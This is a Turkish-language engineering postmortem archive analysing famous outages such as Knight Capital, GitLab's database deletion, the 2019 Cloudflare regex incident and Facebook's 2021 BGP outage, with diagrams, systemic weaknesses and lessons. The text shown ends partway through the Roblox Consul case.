# 💀 Postmortem Arşivi — Ünlü Outage'lardan Dersler

> **"Senior mühendis, kendi başına gelmemiş hatalardan ders çıkarandır."**

Bu doküman, 2012–2025 arasındaki en öğretici 19 üretim olayını ve bir pozitif örneği **yapı-temelli** analiz eder. Her vakada şunlar var: tetikleyici, olayı büyüten koşullar, sistemik zayıflıklar ve genelleştirilebilir dersler. Amaç sansasyon değil; **mimari ve süreç** dersi çıkarmak.

> 🔗 Format: [postmortem-sablon.md](../templates/postmortem-sablon.md) ile uyumlu.
>
> 🔍 **Kaynak kuralı:** Her vakanın altında şirketin kendi postmortem'i veya resmî kurum raporu (SEC, NVD) linklidir. Sayılar bu birincil kaynaklardan alınmıştır (son doğrulama: Aralık 2026). İkincil haberlerde farklı rakamlar görebilirsin; birincil kaynak esastır.

---

## 🧬 Bir Kesintinin Anatomisi

Neredeyse hiçbir büyük kesinti tek bir hatadan doğmaz. Aşağıdaki zincir, bu arşivdeki vakaların ortak iskeletidir. Vakaları okurken her birinde bu kutuları bulmaya çalış:

```mermaid
flowchart LR
  L["😴 Gizli koşul<br/>dead code, test edilmemiş<br/>restore, eski bug"]
  T["⚡ Tetikleyici<br/>deploy, config,<br/>komut, trafik"]
  A["📢 Büyütücü<br/>global rollout, retry storm,<br/>döngüsel bağımlılık"]
  D["🔭 Tespit<br/>monitoring çoğu zaman<br/>aynı anda çöker"]
  M["🩹 Müdahale<br/>rollback, restore,<br/>fiziksel erişim"]
  L --> T --> A --> D --> M
  M -. "action item" .-> L
```

> 💡 **Staff bakışı:** Postmortem'de "tetikleyici"yi düzeltmek kolaydır ve yeterli değildir. Asıl iş, **gizli koşulu** ve **büyütücüyü** ortadan kaldırmaktır. Yarın tetikleyici başka bir şey olacak.

---

## 📑 İçindekiler

```mermaid
timeline
  title Arşivdeki olaylar
  2012 : Knight Capital
  2017 : GitLab DB silme : AWS S3 typo
  2018 : GitHub 43 saniye
  2019 : Verizon BGP leak : Cloudflare regex
  2021 : Slack : Fastly : Akamai : Facebook BGP : Roblox : AWS us-east-1 : log4shell
  2022 : Atlassian
  2023 : Datadog
  2024 : UniSuper / Google Cloud : CrowdStrike
  2025 : AWS DynamoDB DNS : Cloudflare feature file
```

| # | Olay | Yıl | Alan | Ana ders |
|---|---|---|---|---|
| 1 | [Knight Capital](#1-knight-capital--45-dakikada-460-milyon-dolar) | 2012 | Finans | Dead code + flag yeniden kullanımı |
| 2 | [GitLab DB silme](#2-gitlab-2017--production-veritabanı-silindi) | 2017 | DevOps | Backup ≠ restore |
| 3 | [AWS S3 us-east-1](#3-aws-s3-us-east-1-2017--tek-komutta-typo) | 2017 | Cloud | Tooling guard'ı + blast radius |
| 4 | [GitHub 43 saniye](#4-github-2018--43-saniyelik-kopukluk-24-saatlik-kesinti) | 2018 | DevOps | Cross-region failover |
| 5 | [Verizon BGP leak](#5-verizon-bgp-leak-2019--trafik-yanlış-yoldan-aktı) | 2019 | Networking | BGP route filter eksikliği |
| 6 | [Cloudflare regex](#6-cloudflare-2019--tek-regex-tüm-cpuları-yedi) | 2019 | Edge | ReDoS + global rollout |
| 7 | [Slack](#7-slack-2021-ocak--tatil-dönüşü-ağ-doygunluğu) | 2021 | SaaS | Autoscaling'in ağ sorunu altında yanlış çalışması |
| 8 | [Fastly](#8-fastly-2021-haziran--tek-müşteri-configi-uyuyan-bugı-uyandırdı) | 2021 | Edge | Config = code |
| 9 | [Akamai DNS](#9-akamai-2021-temmuz--dns-config-değişikliği) | 2021 | Edge | Config kanalı = deploy kanalı |
| 10 | [Facebook BGP](#10-facebookmeta-2021-ekim--kendini-internetten-sildi) | 2021 | Sosyal | Out-of-band erişim |
| 11 | [Roblox Consul](#11-roblox-2021-ekim--73-saatlik-consul-çöküşü) | 2021 | Gaming | Gizli kritik bağımlılık |
| 12 | [AWS us-east-1](#12-aws-us-east-1-2021-aralık--dahili-ağ-tıkanması) | 2021 | Cloud | Backoff yapmayan client'lar |
| 13 | [log4shell](#13-log4shell-cve-2021-44228--log-satırının-kod-çalıştırması) | 2021 | Güvenlik | Untrusted input → kod yürütme |
| 14 | [Atlassian](#14-atlassian-2022-nisan--bakım-scripti-883-siteyi-sildi) | 2022 | SaaS | Destructive script guard'ı |
| 15 | [Datadog](#15-datadog-2023-mart--güvenlik-yaması-ağı-sildi) | 2023 | Observability | Çoklu bölge ≠ izolasyon |
| 16 | [UniSuper / Google Cloud](#16-unisuper--google-cloud-2024-mayıs--boş-bir-parametre) | 2024 | Cloud | Replikasyon ≠ backup |
| 17 | [CrowdStrike](#17-crowdstrike-falcon-2024-temmuz--dünyayı-durduran-içerik-güncellemesi) | 2024 | Güvenlik | İçerik update'i de kanaryalı gider |
| 18 | [AWS DynamoDB DNS](#18-aws-us-east-1-2025-ekim--dynamodb-dns-race-condition) | 2025 | Cloud | Otomasyonda race condition |
| 19 | [Cloudflare feature file](#19-cloudflare-2025-kasım--boyutu-ikiye-katlanan-dosya) | 2025 | Edge | Üretilmiş config de doğrulanır |
| ✅ | [TigerBeetle](#-pozitif-örnek-tigerbeetle-ve-deterministic-simulation-testing) | — | Finans | Simulation testing (pozitif örnek) |

---

## 1. Knight Capital — 45 dakikada 460 milyon dolar

**📅 Tarih:** 1 Ağustos 2012 · **🕐 Süre:** ~45 dakika · **💥 Etki:** 460 milyon doların üzerinde zarar, şirketin bağımsızlığını kaybetmesi
**📄 Kaynak:** [SEC kararı (34-70694)](https://www.sec.gov/litigation/admin/2013/34-70694.pdf)

### Ne oldu?

Knight, emir yönlendirme sistemi **SMARS**'a NYSE'nin yeni Retail Liquidity Program'ı (RLP) için kod yükledi. Deploy manueldi; bir teknisyen **8 sunucudan birini atladı**. Yeni kod, 2003'ten beri kullanılmayan ama silinmemiş **"Power Peg"** fonksiyonunu tetikleyen eski bir **flag'i yeniden kullanıyordu**. Atlanan sunucuda flag açılınca Power Peg uyandı. 2005'teki bir refactoring yüzünden Power Peg artık "emir doldu mu?" sayacını görmüyordu, bu yüzden **durmadan** emir gönderdi.

```mermaid
sequenceDiagram
  participant Ops as Teknisyen
  participant S as 8 SMARS sunucusu
  participant M as Borsa
  Ops->>S: Yeni RLP kodu (manuel kopyalama)
  Note over S: 7 sunucu yeni kod<br/>1 sunucu ESKİ kod
  Note over S: 08:01 · 97 otomatik e-posta:<br/>"Power Peg disabled"<br/>(kimse aksiyon almadı)
  M->>S: 09:30 · Piyasa açılır, RLP emirleri gelir
  S->>M: Eski sunucu: Power Peg sonsuz emir döngüsü
  Note over Ops: Teşhis için yeni kodu<br/>7 sunucudan geri aldılar
  S->>M: Artık 8 sunucunun hepsi Power Peg çalıştırıyor 😱
  Note over M: 45 dk · 154 hisse · 4 milyon işlem
```

> ⚠️ En çarpıcı detay: Müdahale sırasında **yeni kodu geri almak** sorunu küçültmedi, büyüttü. Flag hâlâ açık olduğu için artık 8 sunucunun hepsi eski Power Peg kodunu çalıştırıyordu. "Rollback her zaman güvenlidir" varsayımı yanlış.

### Sonuç

- 45 dakikada 154 hissede **4 milyondan fazla işlem**, ~397 milyon hisse.
- **460 milyon doların üzerinde** zarar (ilk duyurularda 440 milyon dolar geçer, SEC kararı "460 milyonun üzeri" der).
- Hisse iki günde ~%75 düştü. Knight birkaç gün içinde yatırımcı grubundan **400 milyon dolar kurtarma** aldı, sonra **Getco ile birleşti** (anlaşma Aralık 2012, KCG Holdings 2013).
- SEC, piyasa erişim kuralını (Rule 15c3-5) ihlal ettiği için **12 milyon dolar** ceza kesti.

### Sistemik zayıflıklar

1. **Dead code silinmemişti:** Power Peg 9 yıl boyunca kod tabanında bekledi.
2. **Flag yeniden kullanıldı:** Eski bir isme yeni anlam yüklendi.
3. **Manuel deploy, ikinci göz yok:** Bir sunucuyu atlamak mümkündü ve fark edilmedi.
4. **Uyarılar alarm değildi:** 97 e-posta sadece e-postaydı; kimseyi uyandırmadı.
5. **Kill switch ve risk limiti yoktu:** Emir akışını otomatik kesecek bir eşik bulunmuyordu.

### Genelleştirilebilir dersler

- ☠️ **Dead code ölü değildir.** Silinmedikçe bir gün başka bir şeyle tetiklenir.
- 🚦 **Feature flag ismi yeniden kullanılmaz.** Yeni davranış = yeni flag. Eski flag'in yaşam süresi (sahibi, son kullanma tarihi) takip edilir.
- 🛑 **Para hareket ettiren sistemde kill switch zorunlu:** otomatik eşik + manuel düğme.
- 🤖 **Deploy atomik olmalı:** ya hepsi ya hiçbiri, ve sonunda "tüm node'lar aynı versiyonda mı?" kontrolü.
- 🔙 **Rollback'in de etkisi düşünülür:** Kod geri alınırken flag/config/veri durumu ne olacak?

---

## 2. GitLab 2017 — Production veritabanı silindi

**📅 Tarih:** 31 Ocak 2017 · **🕐 Süre:** ~18 saat kesinti · **💥 Etki:** ~6 saatlik veritabanı verisi kayboldu
**📄 Kaynak:** [GitLab postmortem](https://about.gitlab.com/blog/2017/02/10/postmortem-of-database-outage-of-january-31/)

### Ne oldu?

Spam kaynaklı yük yüzünden secondary veritabanında replication koptu. Gece geç saatte uğraşan bir mühendis, replication'ı sıfırdan kurmak için secondary'deki veri dizinini silmek istedi. Komutu **yanlış sunucunun terminalinde** (primary, `db1`) çalıştırdı. Fark ettiğinde ~300 GB'ın büyük kısmı gitmişti.

Sonra ekip yedeklere döndü ve **beş farklı yedekleme/replikasyon yönteminin hiçbirinin güvenilir çalışmadığını** gördü:

```mermaid
flowchart TB
  X["🔥 Primary DB silindi"] --> B1 & B2 & B3 & B4 & B5
  B1["pg_dump günlük yedek"] --> F1["❌ Sürüm uyumsuzluğu:<br/>pg_dump 9.2 ↔ PostgreSQL 9.6<br/>birkaç byte'lık boş dosya"]
  B2["Hata bildirim e-postaları"] --> F2["❌ DMARC yüzünden<br/>e-postalar reddedilmiş,<br/>kimse görmemiş"]
  B3["Azure disk snapshot"] --> F3["❌ DB sunucuları için<br/>hiç açılmamış"]
  B4["S3'e yedek"] --> F4["❌ Bucket boş"]
  B5["Replication"] --> F5["❌ Zaten kopuk<br/>(olayın başlangıcı)"]
  X --> S["✅ 6 saat önce staging için<br/>elle alınmış LVM snapshot"]
  S --> R["Restore: yavaş disk yüzünden ~18 saat"]
```

### Sonuç

- **~6 saatlik** veritabanı verisi kayboldu: yaklaşık 5.000 proje, 5.000 yorum ve 700 yeni kullanıcı kaydı.
- **Git repository'leri ve wiki'ler etkilenmedi**, çünkü ayrı depolanıyordu.
- Kurtarma süreci YouTube'da canlı yayınlandı. Şeffaflık, olaydan sonra GitLab'e güven kazandırdı.

### Sistemik zayıflıklar

1. **Yedeklerin geri yüklenebilirliği hiç test edilmemişti.** "Yedek alıyoruz" sanılıyordu.
2. **Sessiz başarısızlık:** Yedek script'i hata verdiğinde bildirim kimseye ulaşmıyordu.
3. **Terminaller ayırt edilemiyordu:** Primary ve secondary prompt'u aynı görünüyordu.
4. **Yorgunluk:** Kritik işlem gece geç saatte, tek kişi tarafından yapıldı.

### Genelleştirilebilir dersler

- 🧪 **Backup ≠ restore.** Düzenli olarak **gerçekten geri yükle** ve RTO'yu ölç.
- 🔔 **Yedeğin başarısını monitor et:** "Son 24 saatte doğrulanmış bir restore var mı?" bir metrik olmalı, e-posta değil.
- 🎨 **Production prompt'unu görsel olarak farklılaştır:** renk, hostname banner'ı.
- 👥 **Destructive komutlarda ikinci göz:** Özellikle gece ve yangın anında.

---

## 3. AWS S3 us-east-1 2017 — Tek komutta typo

**📅 Tarih:** 28 Şubat 2017 · **🕐 Süre:** ~4 saat · **💥 Etki:** us-east-1'de S3 ve ona bağlı onlarca AWS servisi
**📄 Kaynak:** [AWS olay özeti](https://aws.amazon.com/message/41926/)

### Ne oldu?

S3 ekibi, faturalama alt sistemindeki yavaşlığı araştırıyordu. Bir mühendis, yerleşik bir playbook'a göre faturalama sunucularından **az sayıda** sunucuyu çıkaracak bir komut çalıştırdı. Parametrelerden biri yanlış girildi ve **çok daha büyük bir sunucu kümesi** devreden çıktı. Bu kümede S3'ün iki kritik alt sistemi vardı: **index** (tüm nesnelerin metadata'sı) ve **placement** (yeni nesnelerin nereye yazılacağı).

Bu alt sistemler yıllardır tam olarak yeniden başlatılmamıştı. S3 o arada çok büyüdüğü için yeniden başlatma ve tutarlılık kontrolleri beklenenden çok uzun sürdü.

### Sonuç

- S3'e bağımlı EC2 (yeni instance), EBS, Lambda gibi AWS servisleri ve binlerce site etkilendi.
- **AWS Service Health Dashboard da S3'e bağımlıydı**, bu yüzden güncellenemedi. AWS durumu bir süre Twitter'dan duyurdu.

### Sistemik zayıflıklar

1. **Tool, tehlikeli girdiyi kabul ediyordu:** Kapasiteyi güvenli minimumun altına düşürmeye izin veriyordu.
2. **Cold start test edilmemişti:** Yıllardır restart edilmemiş bir sistemin ne kadar sürede ayağa kalkacağı bilinmiyordu.
3. **Status sayfası, izlediği sisteme bağımlıydı.**

### Genelleştirilebilir dersler

- 🛡️ **Tehlikeli komutlar guard'lı olmalı:** dry-run, onay, "en fazla N sunucu" limiti tool'un içinde.
- 🐢 **Kapasite yavaş çıkarılır:** AWS sonrasında tool'u kapasiteyi daha yavaş çıkaracak şekilde değiştirdi.
- 🔄 **Cold start'ı periyodik test et.** Hiç restart edilmemiş sistem, en kötü anda ilk kez restart edilir.
- 🌍 **Status sayfası out-of-band host edilir.**
- 🧱 **Hücrelere böl:** AWS, index alt sistemini daha küçük "cell"lere bölmeyi hızlandırdı. Blast radius'u küçültmenin yapısal yolu budur.

---

## 4. GitHub 2018 — 43 saniyelik kopukluk, 24 saatlik kesinti

**📅 Tarih:** 21–22 Ekim 2018 · **🕐 Süre:** 24 saat 11 dakika · **💥 Etki:** Tutarsız ve eski veri, webhook ve GitHub Pages gecikmeleri
**📄 Kaynak:** [GitHub post-incident analysis](https://github.blog/2018-10-30-oct21-post-incident-analysis/)

### Ne oldu?

Arızalı bir 100G optik ekipmanın değiştirildiği rutin bakımda, ABD Doğu Yakası ağ merkezi ile ana Doğu veri merkezi arasındaki bağlantı **43 saniye** koptu. MySQL failover aracı **Orchestrator**, bu süre içinde Batı Yakası'ndaki replikaları primary yaptı. Bağlantı dönünce durum şuydu: Doğu'daki veritabanlarında Batı'ya **henüz replike edilmemiş birkaç saniyelik yazma** vardı. Batı ise artık yeni yazmaları alıyordu.

```mermaid
sequenceDiagram
  participant App as Uygulamalar (Doğu)
  participant E as MySQL Doğu (eski primary)
  participant W as MySQL Batı
  participant O as Orchestrator
  Note over E,W: Bağlantı 43 sn kopar
  App->>E: Birkaç saniyelik yazma<br/>(Batı'ya replike edilemedi)
  O->>W: Batı'yı primary yap
  Note over E,W: Bağlantı geri gelir
  App->>W: Yeni yazmalar artık Batı'ya<br/>(kıtalar arası latency ile)
  Note over E,W: İki tarafta da diğerinde<br/>olmayan veri var
  Note over App,O: Karar: veri bütünlüğü > hızlı kurtarma<br/>Yedekten restore + replay + manuel uzlaştırma
```

GitHub, otomatik geri dönüş yerine **veri bütünlüğünü korumayı** seçti: yedeklerden geri yükledi, replikaları yeniden senkronladı, eksik yazmaları uzlaştırdı. Bu bilinçli bir trade-off'tu. Hiç kullanıcı verisi kaybolmadı, ama kurtarma bir gün sürdü.

### Sistemik zayıflıklar

1. **Orchestrator, uygulamanın desteklemediği bir topolojiye geçebiliyordu:** Uygulamalar, primary'nin kıtanın öbür ucunda olmasına göre tasarlanmamıştı.
2. **Kısa kesinti ile kalıcı kesinti ayırt edilmedi:** 43 saniye, bölgeler arası failover için yeterli sayıldı.
3. **Async replikasyon:** Failover anında replike edilmemiş yazma kalabileceği hesaba katılmamıştı.

### Genelleştirilebilir dersler

- ⏳ **Bölgeler arası failover otomatik ve aceleci olmamalı.** GitHub sonrasında Orchestrator'ın bölge sınırı ötesinde primary seçmesini engelledi.
- 🎯 **Split-brain'e karşı fencing:** Eski primary'nin yazmasını kesin olarak durduran bir mekanizma (fencing token, STONITH) olmalı.
- ⚖️ **Trade-off'u önceden seç:** "Hızlı mı döneriz, tutarlı mı?" sorusunun cevabı olay anında değil, tasarımda verilir.
- 🧪 **Network partition'ı chaos testi ile prova et.**

---

## 5. Verizon BGP Leak 2019 — Trafik yanlış yoldan aktı

**📅 Tarih:** 24 Haziran 2019 · **🕐 Süre:** ~2 saat · **💥 Etki:** Cloudflare, AWS, Linode ve diğerlerine giden trafiğin bir kısmı
**📄 Kaynak:** [Cloudflare analizi](https://blog.cloudflare.com/how-verizon-and-a-bgp-optimizer-knocked-large-parts-of-the-internet-offline-today/)

### Ne oldu?

Pennsylvania'daki ISP **DQE Communications**, trafiği optimize etmek için bir **BGP optimizer** kullanıyordu. Bu araç, internet adres bloklarını **daha küçük parçalara** (more-specific prefix) bölüp iç ağda duyuruyordu. Bu route'lar DQE'nin müşterisi Allegheny Technologies'e, oradan da **Verizon**'a sızdı. Verizon bu route'ları **filtrelemeden** kabul etti ve tüm internete yaydı.

```mermaid
flowchart LR
  D["DQE<br/>BGP optimizer<br/>more-specific route'lar üretir"] --> A["Allegheny<br/>(müşteri)<br/>route'ları yanlışlıkla iletir"]
  A --> V["Verizon AS701<br/>❌ filtre yok<br/>route'ları kabul eder"]
  V --> I["🌍 İnternet<br/>longest prefix match:<br/>daha spesifik route kazanır"]
  I --> J["Trafik küçük bir<br/>ISP'nin hattına akar<br/>→ tıkanma, paket kaybı"]
```

> 💡 **Neden bu kadar etkili oldu?** BGP'de router'lar **en spesifik** route'u seçer (longest prefix match). Optimizer'ın ürettiği küçük bloklar, Cloudflare'in kendi duyurduğu geniş bloklardan daha spesifik olduğu için internet trafiği "kısayol" sandığı küçük bir ISP'ye yöneldi.

### Sistemik zayıflıklar

1. **Verizon müşteri route'larını filtrelemiyordu:** Bir müşteriden yüzlerce yabancı prefix gelmesi bile engellenmedi.
2. **RPKI** (route'un sahibini kriptografik olarak doğrulama) yaygın değildi.
3. **BGP optimizer'ın ürettiği route'lar dışarı sızabiliyordu.**

### Genelleştirilebilir dersler

- 🌐 **Komşudan gelen route filtrelenir:** prefix limiti, IRR tabanlı filtre. MANRS gibi topluluk standartları bunu ister.
- 🔐 **RPKI route origin validation**, ISP ve transit sağlayıcı seçiminde bir kriterdir.
- 🧩 İnternet merkezi değildir, ama bu onu kırılmaz yapmaz. Büyük bir sağlayıcının tek bir eksik filtresi küresel etki yaratır.

---

## 6. Cloudflare 2019 — Tek regex tüm CPU'ları yedi

**📅 Tarih:** 2 Temmuz 2019 · **🕐 Süre:** 27 dakika · **💥 Etki:** Cloudflare ağında trafik %82 düştü, kullanıcılar 502 gördü
**📄 Kaynak:** [Cloudflare detaylı analiz](https://blog.cloudflare.com/details-of-the-cloudflare-outage-on-july-2-2019/)

### Ne oldu?

WAF'a XSS saldırılarını yakalamak için yeni bir kural eklendi. Kural **"simulate" modunda**, yani sadece loglayacak şekilde yayınlandı. Ama simulate modunda da regex **çalışıyordu**. Regex'in sonundaki parça **catastrophic backtracking**'e yol açtı:

```text
.*(?:.*=.*)
```

İç içe `.*` ifadeleri, eşleşme başarısız olduğunda regex motorunun girdiyi neredeyse tüm olası bölünmelerle yeniden denemesine neden olur. Girdi uzadıkça adım sayısı patlar. Kural birkaç saniyede **tüm dünyadaki** sunuculara gitti ve HTTP işleyen CPU'ları %100'e kilitledi.

```mermaid
flowchart LR
  R["WAF kuralı<br/>(simulate modu)"] --> Q["Quicksilver:<br/>saniyeler içinde<br/>global dağıtım"]
  Q --> C["Her istekte regex<br/>backtracking"]
  C --> P["CPU %100<br/>tüm edge'lerde"]
  P --> E["502 · trafik %82 düşer"]
  G["Koruma: CPU tüketim<br/>sınırı"] -. "haftalar önce refactoring'de<br/>yanlışlıkla kaldırılmış" .-x C
```

### Sistemik zayıflıklar

1. **WAF kuralları tasarım gereği anında global dağıtılıyordu:** Saldırılara hızlı yanıt için seçilmiş bu özellik, kötü kuralı da anında yaydı.
2. **Aşırı CPU kullanımını sınırlayan bir koruma, haftalar önce bir refactoring'de yanlışlıkla kaldırılmıştı.**
3. **Regex motoru (PCRE) çalışma süresi garantisi vermiyordu.**
4. **"Simulate" modu zararsız sanıldı**, ama kod yolu aynıydı.

### Genelleştirilebilir dersler

- 📐 **Untrusted input'a uygulanan regex lineer-zamanlı motorla çalışır.** Cloudflare sonrasında RE2 ve Rust regex gibi backtracking yapmayan motorlara geçti.
- 🐤 **"Hızlı dağıtım" ile "kademeli dağıtım" birlikte tasarlanır:** Acil kurallar için bile önce küçük bir yüzde.
- ⏱️ **İstek başına CPU bütçesi** olmalı ve bu koruma testlerle kilitlenmeli; refactoring'de sessizce kaybolmamalı.
- 🧪 **"Sadece logluyor" modları da üretim kodudur.** Aynı riskleri taşır.

---

## 7. Slack 2021 Ocak — Tatil dönüşü ağ doygunluğu

**📅 Tarih:** 4 Ocak 2021 · **🕐 Süre:** Birkaç saat ciddi bozulma · **💥 Etki:** Yılın ilk iş gününde Slack büyük ölçüde kullanılamadı
**📄 Kaynak:** [Slack Engineering postmortem](https://slack.engineering/slacks-outage-on-january-4th-2021/)

### Ne oldu?

Tatilden sonraki ilk iş sabahı, istemcilerin cache'leri soğuktu: herkes aynı anda bağlanıp normalden fazla veri çekti. Slack'in AWS'deki VPC'lerini bağlayan **Transit Gateway (TGW)**'lerden biri bu ani artışa yetişemedi ve **paket düşürmeye** başladı. TGW, AWS'nin yönettiği ve normalde şeffaf ölçeklenmesi gereken bir bileşendi.

Ardından Slack'in kendi otomasyonu olayı büyüttü:

```mermaid
flowchart TB
  A["Tatil sonrası soğuk cache<br/>+ sabah trafiği"] --> B["Transit Gateway<br/>yetişemez, paket düşer"]
  B --> C["Sunucular ağı bekler<br/>CPU kullanımı DÜŞER"]
  C --> D["Autoscaling: 'CPU düşük'<br/>→ web tier'ı küçültür"]
  D --> E["Kalan sunuculara<br/>daha fazla yük"]
  E --> F["Autoscaling panik:<br/>~1.200 sunucu eklemeye çalışır"]
  F --> G["Provisioning servisi<br/>OS ve AWS limitlerine takılır<br/>yeni sunucular bozuk açılır"]
  G --> E
  B -. "AWS TGW kapasitesini<br/>elle artırır" .-> H["Toparlanma"]
```

### Sistemik zayıflıklar

1. **Autoscaling, CPU'yu sağlık sinyali sanıyordu:** Ağ beklerken CPU düşer; sistem "boşta" sanıp küçüldü.
2. **Provisioning servisi büyük ölçekli acil genişlemeye hiç test edilmemişti.** Açık dosya limiti ve hesap kotalarına takıldı.
3. **Kritik ağ bileşeni, Slack'in görmediği ve kontrol edemediği bir yerde ölçekleniyordu.**

### Genelleştirilebilir dersler

- 📉 **Autoscaling sinyalini doğru seç:** CPU tek başına yanıltır. Gecikme, kuyruk derinliği ve hata oranı da hesaba katılır.
- 🧯 **Acil ölçek büyütmeyi prova et:** "Bir anda 1.000 sunucu gerekirse provisioning hattımız dayanır mı?"
- ❄️ **Soğuk başlangıç anlarını bil:** tatil dönüşü, büyük kampanya, cache temizliği. Kapasiteyi önceden ısıt.
- ☁️ **Yönetilen servisin limitleri senin limitindir:** Sağlayıcıyla kapasite planı önceden konuşulur.

---

## 8. Fastly 2021 Haziran — Tek müşteri config'i uyuyan bug'ı uyandırdı

**📅 Tarih:** 8 Haziran 2021 · **🕐 Süre:** 49 dakikada ağın %95'i geri geldi · **💥 Etki:** Ağın %85'i hata döndü; Reddit, NYT, BBC, gov.uk, Amazon, Twitch
**📄 Kaynak:** [Fastly olay özeti](https://www.fastly.com/blog/summary-of-june-8-outage)

### Ne oldu?

12 Mayıs'ta dağıtılan bir yazılım sürümü, belirli koşullarda tetiklenen **uyuyan (dormant) bir bug** içeriyordu. 8 Haziran'da bir müşteri **tamamen geçerli** bir config değişikliği yaptı. Config tüm ağa dağıtıldı ve bug'ı tetikleyen koşulları oluşturdu. Ağın %85'i hata döndürmeye başladı.

Fastly bir dakika içinde tespit etti, config'i buldu ve devre dışı bıraktı. Hızlı müdahale, olayın büyüklüğüne göre kısa sürmesini sağladı.

### Sistemik zayıflıklar

1. **Bug, test senaryolarında olmayan bir config kombinasyonuyla tetikleniyordu.**
2. **Tek tenant'ın config'i, tüm tenant'ları paylaşılan altyapı üzerinden etkiledi.**

### Genelleştirilebilir dersler

- 🐛 **Config değişikliği = kod değişikliği.** Aynı test, kademeli dağıtım ve geri alma disiplini uygulanır.
- 🧱 **Multi-tenant platformda tenant izolasyonu:** Bir müşterinin girdisi diğerlerinin yolunu kesmemeli.
- ⚡ **Hızlı tespit ve "kapat" düğmesi** ciddi bir hasarı kısa bir kesintiye çevirir.
- 🎲 **Fuzzing:** Müşteri config'leri gibi geniş girdi uzaylarını rastgele kombinasyonlarla test et.

---

## 9. Akamai 2021 Temmuz — DNS config değişikliği

**📅 Tarih:** 22 Temmuz 2021 · **🕐 Süre:** ~1 saat (15:45–16:44 UTC) · **💥 Etki:** Akamai Edge DNS'e bağlı birçok büyük site erişilemedi
**📄 Kaynak:** [Akamai açıklaması](https://www.akamai.com/blog/news/akamai-summarizes-service-disruption-resolved)

### Ne oldu?

Akamai, yakında çıkacak bir ürünün yük dengeleme kontrolüne hazırlık olarak bir **yazılım config güncellemesi** gönderdi. Bu güncelleme, Edge DNS sistemindeki bir bug'ı tetikledi. Akamai bunun bir siber saldırı olmadığını açıkladı. Değişikliği geri alınca servis düzeldi.

### Sistemik zayıflıklar

1. **Hazırlık amaçlı bir config değişikliği, kritik bir veri yolunu etkileyebiliyordu.**
2. **Config kanalı, kod deploy'u kadar sıkı korunmuyordu.** Akamai sonrasında bu config kanalındaki değişiklikleri durdurup yazılım güncelleme sürecini gözden geçirdi.

### Genelleştirilebilir dersler

- 🔄 **Her config kanalı bir deploy kanalıdır:** kademeli dağıtım, otomatik geri alma.
- 🌐 **DNS, internetin "kök bağımlılığı"dır.** DNS sağlayıcısında yaşanan bir sorun, arkasındaki her şeyi görünmez yapar. Kritik alan adları için ikincil DNS sağlayıcısı düşünülür.
- ⏰ **Geri alma hızlı olduğu için olay ~1 saatte kaldı.** Rollback'i hızlı ve prova edilmiş tutmak, MTTR'ı doğrudan düşürür.

---

## 10. Facebook/Meta 2021 Ekim — Kendini internetten sildi

**📅 Tarih:** 4 Ekim 2021 · **🕐 Süre:** ~6 saat · **💥 Etki:** Facebook, Instagram, WhatsApp, Messenger ve iç araçlar tamamen erişilemez
**📄 Kaynak:** [Meta Engineering açıklaması](https://engineering.fb.com/2021/10/05/networking-traffic/outage-details/)

### Ne oldu?

Rutin bakımda, global backbone kapasitesini **ölçmek** için bir komut çalıştırıldı. Komut yanlışlıkla backbone'daki **tüm bağlantıları** kapattı. Bu tür komutları denetleyen bir audit aracı vardı, ama içindeki bir bug komutu durduramadı.

Sonra güvenlik amaçlı tasarlanmış bir davranış olayı tamamladı: Meta'nın DNS sunucuları, veri merkezlerine ulaşamazlarsa **kendi BGP duyurularını geri çekecek** şekilde tasarlanmıştı (sağlıksız bir DNS sunucusuna trafik gitmesin diye). Backbone gidince tüm DNS sunucuları "sağlıksızım" dedi ve kendini internetten sildi.

```mermaid
flowchart TB
  C["Kapasite ölçüm komutu"] --> AU{"Audit aracı"}
  AU -- "bug: durdurmaz" --> BB["Tüm backbone<br/>bağlantıları kopar"]
  BB --> DNS["DNS sunucuları veri<br/>merkezine ulaşamaz"]
  DNS --> W["Tasarım gereği:<br/>BGP duyurularını geri çeker"]
  W --> X["facebook.com, instagram.com,<br/>whatsapp.net DNS'te yok"]
  BB --> T["İç araçlar da çöker<br/>uzaktan müdahale imkânsız"]
  T --> P["Mühendisler veri merkezine<br/>fiziksel gider<br/>güvenlik önlemleri yavaşlatır"]
```

### Sistemik zayıflıklar

1. **Tek komutun blast radius'u sınırsızdı:** Tüm backbone'u tek seferde etkileyebiliyordu.
2. **Güvenlik mekanizması (audit) bug'lıydı ve tek savunma hattıydı.**
3. **Out-of-band erişim yetersizdi:** Uzaktan kurtarma için kullanılacak araçlar da aynı ağa bağlıydı.
4. **"Sağlıksızsan geri çekil" mantığı her sunucuda aynı anda tetiklendi:** Yerel olarak doğru bir karar, global olarak felakete dönüştü.

### Genelleştirilebilir dersler

- 🚪 **Out-of-band yönetim zorunlu:** Ayrı ağ, ayrı kimlik doğrulama, fiziksel erişim prosedürü.
- 🔌 **Operatör araçları, kurtarmaya çalıştıkları sisteme bağımlı olamaz.**
- 🧮 **"Hepsi aynı anda" senaryosunu düşün:** Her node için doğru olan otomatik karar, tüm node'lar aynı anda verdiğinde ne olur?
- 🎚️ **Tehlikeli komutlarda kademeli uygulama** ve iki kişi onayı.

---

## 11. Roblox 2021 Ekim — 73 saatlik Consul çöküşü

**📅 Tarih:** 28–31 Ekim 2021 · **🕐 Süre:** 73 saat · **💥 Etki:** Roblox tamamen kapalı
**📄 Kaynak:** [Roblox Return to Service postmortem](https://about.roblox.com/newsroom/2022/01/roblox-return-to-service-10-28-10-31-2021)

### Ne oldu?

Roblox'un service discovery, health check ve config altyapısı **HashiCorp Consul** üzerindeydi. Olaydan önceki aylarda Consul 1.10'a geçip yeni **streaming** özelliğini açmışlardı. Olağandışı yüksek okuma/yazma yükü altında iki sorun birleşti:

1. Consul'ün streaming özelliği yoğun yük altında aşırı **contention** yarattı.
2. Consul'ün leader election ve replikasyon için kullandığı **BoltDB**, Roblox'un yük deseninde patolojik bir performans sorununa girdi.

Consul yavaşlayınca ona bağlı her şey durdu. Daha kötüsü, Roblox'un **telemetri sistemi de Consul'e bağımlıydı**; ekip sorunu görmek için kullanacağı araçlardan da mahrum kaldı. Roblox ve HashiCorp mühendisleri birlikte çalıştı. Streaming kapatıldı, BoltDB sorunu giderildi ve servis kademeli olarak geri açıldı.

### Sistemik zayıflıklar

1. **Tek ve kritik bir bağımlılık:** Neredeyse tüm servisler tek bir Consul kümesine bağlıydı.
2. **Döngüsel bağımlılık:** Sorunu teşhis edecek telemetri, sorunlu sisteme bağlıydı.
